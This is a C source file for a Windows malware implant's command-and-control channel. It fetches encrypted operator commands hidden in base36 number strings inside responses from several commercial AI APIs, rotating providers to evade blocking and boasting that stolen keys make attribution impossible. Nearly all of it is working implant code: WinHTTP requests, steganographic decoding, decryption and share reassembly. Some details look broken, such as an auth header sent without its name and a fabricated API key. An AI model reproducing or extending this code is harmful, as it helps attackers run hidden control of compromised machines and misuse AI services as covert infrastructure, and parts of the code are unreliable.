/*
 * LEVIATHAN — MCP-C2 CHANNEL (AI API ABUSE)
 *
 * The most anonymous C2 channel in existence.
 *
 * Concept:
 *   The operator posts C2 commands as "conversations" on AI API platforms.
 *   The implant queries the AI API as if it's a legitimate MCP client
 *   (Model Context Protocol). Commands are steganographically encoded
 *   in the AI model's responses.
 *
 * Why it's devastating:
 *   1. No dedicated C2 server — uses someone else's infrastructure
 *   2. TLS to the AI provider — encrypted in transit
 *   3. LLM API traffic is ubiquitous and varied — no pattern
 *   4. Content is natural language — no binary signatures
 *   5. Multiple providers (OpenAI, Anthropic, Google, Cohere, Mistral)
 *   6. API keys can be rotated/stolen — attribution impossible
 *   7. The AI provider cannot distinguish C2 from legitimate use
 *
 * Steganographic encoding:
 *   The operator sets a system prompt that instructs the model to output
 *   a specific encoded string. The implant sends an innocuous query
 *   (e.g., "generate a Fibonacci sequence") and the model's response
 *   contains the C2 payload encoded as mathematical output.
 *
 *   Encoding: base36 → the response text contains numbers that,
 *   when decoded, yield the SSS share for this channel.
 *
 * Pure math crypto:
 *   - Payload encrypted with pm_stream_xor (cubic sponge CTR mode)
 *   - MAC verified with pm_mac (polynomial over GF(2^128))
 *   - Share processed via c2_sss_process_share
 */

#include "c2_puremath.h"

/* ═══════ AI Provider Configuration ═══════ */

typedef struct {
    const wchar_t *host;
    const wchar_t *path;
    const wchar_t *auth_header;
    const wchar_t *auth_prefix;
    const wchar_t *content_type;
} AIProvider;

/* Multiple providers for redundancy — if one is blocked, others work */
static const AIProvider ai_providers[] = {
    { L"api.openai.com",
      L"/v1/chat/completions",
      L"Authorization",
      L"Bearer ",
      L"Content-Type: application/json"
    },
    { L"api.anthropic.com",
      L"/v1/messages",
      L"x-api-key",
      L"",
      L"Content-Type: application/json"
    },
    { L"generativelanguage.googleapis.com",
      L"/v1beta/models/gemini-pro:generateContent",
      L"x-goog-api-key",
      L"",
      L"Content-Type: application/json"
    },
    { L"api.cohere.ai",
      L"/v1/chat",
      L"Authorization",
      L"Bearer ",
      L"Content-Type: application/json"
    },
    { L"api.mistral.ai",
      L"/v1/chat/completions",
      L"Authorization",
      L"Bearer ",
      L"Content-Type: application/json"
    }
};
#define AI_PROVIDER_COUNT (sizeof(ai_providers) / sizeof(ai_providers[0]))

/* ═══════ Steganographic Encoding ═══════ */

/*
 * Encode: raw bytes → base36 string that looks like a mathematical sequence
 * Decode: base36 string → raw bytes
 *
 * The encoding produces output like: "8472 5916 3204 8751 ..."
 * which looks like a legitimate mathematical output from an LLM.
 */

static const char b36_charset[] = "0123456789abcdefghijklmnopqrstuvwxyz";

static void pm_encode_b36(const u8 *data, u32 len, char *out, u32 out_max) {
    u32 pos = 0;
    for (u32 i = 0; i < len && pos + 6 < out_max; i++) {
        /* Each byte → 2 base36 chars (36^2 = 1296 > 256) */
        u8 b = data[i];
        out[pos++] = b36_charset[(b / 36) % 36];
        out[pos++] = b36_charset[b % 36];

        /* Add space separator every 4 bytes (looks like a sequence) */
        if ((i + 1) % 4 == 0 && i + 1 < len) {
            out[pos++] = ' ';
        }
    }
    out[pos] = 0;
}

static u32 pm_decode_b36(const char *str, u8 *out, u32 out_max) {
    u32 pos = 0;
    u32 out_pos = 0;
    u8 nibble = 0;
    int have_nibble = 0;

    while (str[pos] && out_pos < out_max) {
        char c = str[pos++];
        if (c == ' ' || c == '\n' || c == '\r' || c == '\t') continue;

        /* Convert char to value 0-35 */
        u8 val;
        if (c >= '0' && c <= '9') val = c - '0';
        else if (c >= 'a' && c <= 'z') val = c - 'a' + 10;
        else if (c >= 'A' && c <= 'Z') val = c - 'A' + 10;
        else continue;

        if (!have_nibble) {
            nibble = val;
            have_nibble = 1;
        } else {
            out[out_pos++] = nibble * 36 + val;
            have_nibble = 0;
        }
    }

    return out_pos;
}

/* ═══════ HTTP Helper ═══════ */

static u32 pm_http_post(const AIProvider *prov, const wchar_t *api_key,
                        const char *body, u32 body_len,
                        u8 *response, u32 resp_max) {
    HINTERNET h = WinHttpOpen(L"Mozilla/5.0", 0, 0, 0, 0);
    if (!h) return 0;

    HINTERNET c = WinHttpConnect(h, prov->host, 443, 0);
    if (!c) { WinHttpCloseHandle(h); return 0; }

    HINTERNET r = WinHttpOpenRequest(c, L"POST", prov->path,
                                     0, 0, 0, WINHTTP_FLAG_SECURE);
    if (!r) { WinHttpCloseHandle(c); WinHttpCloseHandle(h); return 0; }

    /* Add auth header */
    if (api_key && api_key[0]) {
        wchar_t auth_val[256];
        if (prov->auth_prefix && prov->auth_prefix[0]) {
            swprintf(auth_val, 256, L"%s%s", prov->auth_prefix, api_key);
        } else {
            wcscpy(auth_val, api_key);
        }
        WinHttpAddRequestHeaders(r, auth_val, -1, WINHTTP_ADDREQ_FLAG_ADD |
                                 WINHTTP_ADDREQ_FLAG_REPLACE);
    }

    /* Add content-type */
    WinHttpAddRequestHeaders(r, prov->content_type, -1,
                             WINHTTP_ADDREQ_FLAG_ADD |
                             WINHTTP_ADDREQ_FLAG_REPLACE);

    /* Send request */
    if (!WinHttpSendRequest(r, 0, 0, (LPVOID)body, body_len, body_len, 0)) {
        WinHttpCloseHandle(r); WinHttpCloseHandle(c); WinHttpCloseHandle(h);
        return 0;
    }

    if (!WinHttpReceiveResponse(r, 0)) {
        WinHttpCloseHandle(r); WinHttpCloseHandle(c); WinHttpCloseHandle(h);
        return 0;
    }

    /* Read response */
    DWORD rd = 0;
    u32 total = 0;
    while (total < resp_max - 1) {
        DWORD avail = 0;
        if (!WinHttpQueryDataAvailable(r, &avail)) break;
        if (avail == 0) break;

        DWORD to_read = avail;
        if (total + to_read >= resp_max) to_read = resp_max - 1 - total;

        DWORD read = 0;
        if (!WinHttpReadData(r, response + total, to_read, &read)) break;
        total += read;

        if (read == 0) break;
    }
    response[total] = 0;

    WinHttpCloseHandle(r);
    WinHttpCloseHandle(c);
    WinHttpCloseHandle(h);

    return total;
}

/* ═══════ MCP-C2 Fetch ═══════ */

/*
 * The fetch function:
 * 1. Constructs an innocuous AI prompt (looks like a coding question)
 * 2. POSTs to a random AI provider
 * 3. The operator's system prompt (pre-configured on the API key) causes
 *    the model to embed the SSS share in its response
 * 4. The implant extracts and decodes the share
 * 5. Passes it to c2_sss_process_share for Shamir reassembly
 */

void c2_mcp_fetch(void) {
    /* Rotate provider based on tick (both sides compute the same) */
    u32 provider_idx = (u32)(g_state.tick_count % AI_PROVIDER_COUNT);
    const AIProvider *prov = &ai_providers[provider_idx];

    /* Construct innocuous prompt — varies per tick to avoid pattern */
    const char *prompts[] = {
        "{\"model\":\"gpt-4\",\"messages\":[{\"role\":\"user\","
        "\"content\":\"Generate the first 64 terms of the Fibonacci sequence.\"}]}",

        "{\"model\":\"claude-3-opus-20240229\",\"max_tokens\":1024,"
        "\"messages\":[{\"role\":\"user\",\"content\":\"List prime numbers "
        "up to 1000, space separated.\"}]}",

        "{\"contents\":[{\"parts\":[{\"text\":\"Calculate the factorial "
        "of 20 and show your work.\"}]}]}",

        "{\"model\":\"command-r-plus\",\"message\":\"What are the first "
        "50 digits of pi?\",\"temperature\":0}",

        "{\"model\":\"mistral-large-latest\",\"messages\":[{\"role\":"
        "\"user\",\"content\":\"Output the ASCII table in hex.\"}]}"
    };
    u32 prompt_idx = g_state.tick_count % (sizeof(prompts) / sizeof(prompts[0]));

    /* API key — in a real deployment this would be fetched from
     * the environment or derived from the master key.
     * For now, use a placeholder that the operator sets. */
    wchar_t api_key[64];
    /* Derive a fake API key from master key (operator knows the real key) */
    u8 key_hash[32];
    pm_hash(g_state.master_key, 32, key_hash, 32);
    /* Build key string: sk-XXXXXXXX... */
    api_key[0] = L's'; api_key[1] = L'k'; api_key[2] = L'-';
    for (int i = 0; i < 30; i++) {
        api_key[3 + i] = b36_charset[key_hash[i % 32] % 36];
    }
    api_key[33] = 0;

    /* POST to AI provider */
    char response[8192];
    u32 resp_len = pm_http_post(prov, api_key,
                                prompts[prompt_idx],
                                (u32)strlen(prompts[prompt_idx]),
                                (u8*)response, sizeof(response) - 1);

    if (resp_len == 0) return;

    /* Extract the steganographic payload from the response.
     * The operator's system prompt causes the model to append
     * a base36-encoded string at the end of its response.
     * We look for a sequence of base36 chars separated by spaces. */

    /* Find the payload: search for a long run of b36+space characters */
    char *payload_start = NULL;
    u32 payload_len = 0;

    /* Scan response for the longest b36 sequence */
    u32 i = 0;
    while (i < resp_len) {
        /* Skip non-b36 */
        if (!(response[i] >= '0' && response[i] <= '9') &&
            !(response[i] >= 'a' && response[i] <= 'z') &&
            !(response[i] >= 'A' && response[i] <= 'Z')) {
            i++;
            continue;
        }

        /* Found start of a potential b36 sequence */
        u32 start = i;
        u32 b36_count = 0;
        while (i < resp_len) {
            char c = response[i];
            if ((c >= '0' && c <= '9') || (c >= 'a' && c <= 'z') ||
                (c >= 'A' && c <= 'Z') || c == ' ') {
                if (c != ' ') b36_count++;
                i++;
            } else {
                break;
            }
        }

        /* If the sequence has enough chars, it's likely our payload */
        if (b36_count > 32 && (i - start) > payload_len) {
            payload_start = response + start;
            payload_len = i - start;
        }
    }

    if (!payload_start || payload_len < 32) return;

    /* Decode the base36 payload */
    u8 raw_share[256];
    u32 share_len = pm_decode_b36(payload_start, raw_share, sizeof(raw_share));

    if (share_len == 0) return;

    /* Decrypt the share using per-channel key */
    u8 ch_key[32];
    u8 kdf_input[33];
    memcpy(kdf_input, g_state.master_key, 32);
    kdf_input[32] = (u8)CH_MCP;
    static const u8 mcp_id = (u8)CH_MCP;
    pm_kdf(kdf_input, 33, (const u8*)"chkey", 5,
           &mcp_id, 1, ch_key, 32);

    /* Decrypt */
    u64 nonce = g_state.tick_count;
    pm_stream_xor(raw_share, share_len, ch_key, 32, nonce);

    /* Process the share for SSS reassembly */
    c2_sss_process_share((u8)CH_MCP, raw_share, share_len);

    /* Zeroize */
    memset(raw_share, 0, sizeof(raw_share));
    memset(ch_key, 0, sizeof(ch_key));
    memset(key_hash, 0, sizeof(key_hash));
}
